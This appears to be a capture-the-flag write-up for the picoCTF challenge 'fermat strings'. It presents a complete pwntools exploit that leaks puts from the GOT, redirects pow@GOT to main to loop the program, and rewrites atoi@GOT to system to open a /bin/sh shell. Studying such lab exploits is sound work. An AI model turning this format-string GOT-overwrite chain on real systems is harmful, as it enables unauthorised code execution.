---
title: "fermat strings"
date: 2026-12-26
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 80
arch: "x86-64"
format: "ELF"
time: "2.5 hr"
minutes: 150
tags: ["format string", "GOT overwrite", "libc leak", "loop"]
class: ["Format string", "Leaks & ASLR"]
---
`file chall`
![screenshot](/img/crackmes/fermat-strings/558c33790f7c7ce3a3cd57d16bcfa20b.png)

`checksec chall`
![screenshot](/img/crackmes/fermat-strings/d526c9d49b2038ab35740650bb0e4b0f.png)

here is what the program outputs:
![screenshot](/img/crackmes/fermat-strings/cce7bcf40939c6177541a4ed49612d9b.png)

In ghidra, I found this format string vulnerability:
![screenshot](/img/crackmes/fermat-strings/4198851bb68b0f8efd30621e753e8f7f.png)

and here it is in action:
![screenshot](/img/crackmes/fermat-strings/9debb39c6a2e94055a76b7ebfee2820e.png)

and here I was able to find that our input goes on the slot 10 of the stack:

There is no point in trying to decode the hex values because I can see that this program never actually reads the `flag.txt` file anywhere, so I'm assumming this is a pop a shell problem

Forgot to mention but to even get our format string vulnerability to work we have to pass a variable into the input that is not a zero, so something like `1.AAAAAAAA.%p.%p.%p...` would work, if we tried it without the one in the start, then it would give us the error message due to the `atoi()` function looking for non zero integers

so, to test out a leak for `puts` in the `Global Offset Table` I assembled this pwntools script:

```python
from pwn import *
p = process("/home/sin/Downloads/fermat/chall")
#context.log_level = 'debug'
#our input goes on slot 10, could leak onto 11

#objdump -R chall | grep puts

puts_got = 0x601018 #leak the address of puts in the global offset table, to find the base

#payloads
B = b"1"
A = b"1%11$s" + b"AA" + p64(puts_got)

p.recvuntil(b'A: ')
p.sendline(A)
p.recvuntil(b'B: ')
p.sendline(B)

p.recvuntil(b"Calculating for A: 1")
puts = u64(p.recv(6).ljust(8, b"\x00"))   #get the mangled output into an address

print(puts)
p.interactive()
```

and here is what the output was:
![screenshot](/img/crackmes/fermat-strings/e9b8608f845b74d0c736586fc109c244.png)

now that mangled looking string, is actually 

```bash
\xd0 y    \x08 \x83 N    ~
d0   79   08   83   4e   7e
```

so, `0x7e4e830879d0`

and to save that in our pwntools script we can just do

```python
p.recvuntil(b'A: ')
p.sendline(A)
p.recvuntil(b'B: ')
p.sendline(B)

p.recvuntil(b"Calculating for A: 1")
puts = u64(p.recv(6).ljust(8, b"\x00"))   #get the mangled output into an address
```

Next, we were also given a dockerfile with this challenge, here is what it said:

![screenshot](/img/crackmes/fermat-strings/cf5b155d0b148d92d979bab5c56657a1.png)

so I ran the command:

```bash
docker run --rm ubuntu@sha256:703218c0465075f4425e58fac086e09e1de5c340b12976ab9eb8ad26615c3715 \
  cat /lib/x86_64-linux-gnu/libc.so.6 > libc.so.6
```

that command extracted the contents into the `libc.so.6` file, we need to do that to be able to find `system`'s address. We can not compute it from the `puts` leak alone, the gap between them is what we need.

`system = puts_leak - puts_offset + system_offset`. Both offets are in the libc file, Different libc = different offsets = wrong `system` = crash

after all of those manipulations, I verified that the base address ends in `000` with the following commands within my script:

```python
A = b"1%11$s" + b"AA" + p64(puts_got)                            # "1" passes atoi; %11$s derefs arg11; "AA" pads to 8B
B = b"1"                                                         # B only needs nonzero atoi

p.recvuntil(b'A: '); p.sendline(A)                              # send format string as A
p.recvuntil(b'B: '); p.sendline(B)                              # send B

p.recvuntil(b"Calculating for A: 1")                            # eat prefix through the atoi "1"
puts = u64(p.recv(6).ljust(8, b"\x00"))                         # next 6 bytes = live puts addr
#to leak the puts

libc.address = puts - libc.sym['puts'] #to find the base address

log.info("base   = %#x", libc.address) #sanity print
```

Program exits after one printf. I need it to loop. The only libc call after the bug is pow, so I overwrite pow@GOT with main. No leak needed — main is static (no PIE).

```python
A = b"1".ljust(8, b"_") + fmtstr_payload(11, {pow_got: main}, write_size='short')
B = b"1"
```

This segfaulted. The core showed pow@GOT = main + 0x1b — 27 too high. printf prints "Calculating for A: " (19) + my "1______" (8) = 27 chars before my specifiers. fmtstr_payload counts from 0, so I tell it the real start:

```python
A = b"1".ljust(8, b"_") + fmtstr_payload(11, {pow_got: main}, write_size='short', numbwritten=27)  # 19 + 8 = 27
```

Now the banner re-prints instead of exiting. The loop works, and ASLR stays frozen for the rest.

One sync fix: recvuntil(b'A: ') kept matching "for A: " in the output line. I eat the whole line each round:

```python
p.recvuntil(b"\n")   # resync to the real prompt
```

Stage 2 is the leak I already built, now running on iteration 2.

Stage 3 overwrites atoi@GOT with system. Same primitive, same numbwritten=27:


```python
A = b"1".ljust(8, b"_") + fmtstr_payload(11, {atoi_got: libc.sym['system']}, write_size='short', numbwritten=27)
```

Why atoi: it runs on my raw input as arg 1. system wants a string as arg 1. They line up. So I send /bin/sh and atoi("/bin/sh") becomes system("/bin/sh").

Full exploit:

```python
from pwn import *

context.binary = elf = ELF('/home/sin/Downloads/fermat/chall')   # arch/endian + GOT syms
libc = ELF('/home/sin/Downloads/fermat/libc.so.6')               # libc from the docker image
p = remote('mars.cylabacademy.net', 31929)                       # process(elf.path) to test local

pow_got  = elf.got['pow']                                        # loop target
puts_got = elf.got['puts']                                       # leak target
atoi_got = elf.got['atoi']                                       # hijack target
main     = elf.sym['main']                                       # loop re-entry (static)

def rnd(A, B):                                                   # one in-sync iteration
    p.recvuntil(b'A: '); p.sendline(A)                          # format string in A
    p.recvuntil(b'B: '); p.sendline(B)                          # B passes atoi

# stage 1: pow -> main, start the loop
rnd(b"1".ljust(8, b"_") + fmtstr_payload(11, {pow_got: main}, write_size='short', numbwritten=27), b"1")
p.recvuntil(b"\n")                                               # resync

# stage 2: leak puts (ASLR now frozen)
rnd(b"1%11$s" + b"AA" + p64(puts_got), b"1")                    # puts_got at arg 11
p.recvuntil(b"Calculating for A: 1")                            # eat prefix through atoi "1"
puts = u64(p.recv(6).ljust(8, b"\x00"))                        # 6 bytes = live puts
p.recvuntil(b"\n")                                             # resync
libc.address = puts - libc.sym['puts']                         # recover base
log.info("system = %#x", libc.sym['system'])

# stage 3: atoi -> system
rnd(b"1".ljust(8, b"_") + fmtstr_payload(11, {atoi_got: libc.sym['system']}, write_size='short', numbwritten=27), b"1")
p.recvuntil(b"\n")                                             # resync

# stage 4: atoi("/bin/sh") == system("/bin/sh")
p.recvuntil(b'A: '); p.sendline(b"/bin/sh")                    # triggers system("/bin/sh")
p.recvuntil(b'B: '); p.sendline(b"1")

p.interactive()
```

Run it, cat flag.txt, done.
![screenshot](/img/crackmes/fermat-strings/10d029aaacaa807ca7347af9296a1d05.png)
